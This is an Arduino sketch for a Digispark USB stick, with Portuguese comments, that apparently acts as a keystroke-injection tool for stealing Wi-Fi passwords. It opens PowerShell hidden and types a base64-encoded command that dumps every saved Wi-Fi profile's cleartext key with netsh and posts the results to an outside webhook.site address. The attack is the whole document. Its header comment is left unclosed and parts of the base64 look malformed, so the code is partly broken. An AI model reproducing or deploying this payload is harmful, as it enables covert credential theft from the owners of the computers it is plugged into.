/*
 * Projeto: Digispark Wi-Fi Password Extractor
 * Descrição: Automatização HID para exportação de perfis de rede.
 * Autor: Pedro Lingeardi
 #include "DigiKeyboard.h"

void setup() {
  pinMode(1, OUTPUT);
}

void loop() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(2000); 
  digitalWrite(1, HIGH);

  // 1. Abre o Executar
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(1000); 

  // 2. Digita 'powershell' e dá o ENTER (com pausa)
  DigiKeyboard.print("powershell");
  DigiKeyboard.delay(500); 
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  
  // 3. ESPERA A JANELA ABRIR (Aumentei para 5 segundos)
  DigiKeyboard.delay(5000); 

  // 4. Digita o prefixo do comando ANTES do Base64
  DigiKeyboard.print("powershell -NoP -W Hidden -e ");
  DigiKeyboard.delay(500);

  // 5. O Bloco Base64 (seu payload)
  DigiKeyboard.print("JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AdwBlAGIAaABvAG8AawAuAHMAaQB0AGUALwBmADgAMAA0AGQAZAAyAGYALQBhADYAZgAzAC0ANABlAGQAMgAtADkAMABjADMALQBkAGYANQA0AGQAMwA2ADUAZQA3AGMAZAAnADsAJABzAD0AbgBlAHQAcwBoACAAdwBsAGEAbgAgAHMAaABvAHcAIABwAHIAbwBmAGkAbABlAHMAfABTAGUAbABlAGMAtAAtAFMAdAByAGkAbgBnACAAIgBcADoAKAAuACsAKQAkACIAfAAlAHsAJABuAD0AJABfAC4ATQBhAHQAYwBoAGUAcwAuAEcAcgBvAHUAcABzAFsAMQBdAC4AVgBhAGwAdQBlAC4AVAByAGkAbwBtACgAKQA7AG4AZQB0AHMAaAAAIAB3AGwAYQBuACAAcwBoAG8AdwAgAHAAcgBvAGYAaQBsAGUAIABuAGEAbQBlAD0AIgAkAG4AIgAgAGsAZQB5AD0AYwBsAGUAYQByAH0AfABTAGUAbABlAGMAtAAtAFMAdAByAGkAbgBnACAAIgBLAGUAeQAgAEMAbwBuAHQAZQBuAHQAIgA7AEkAbgB2AG8AawBlAC0AUgBlAHMAdABNAAGUAdABoAG8AZAAgACQAdQAgAC0ATQBlAHQAaABvAGQAIABQAG8AcwB0ACAALQBCAG8AZAB5ACAAKAAkAHMAfABPAHUAdAAtAFMAdAByAGkAbgBnACkA");
  
  // 6. Dá o Enter final
  DigiKeyboard.delay(500);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  
  digitalWrite(1, LOW);
  for(;;){ delay(1000); }
}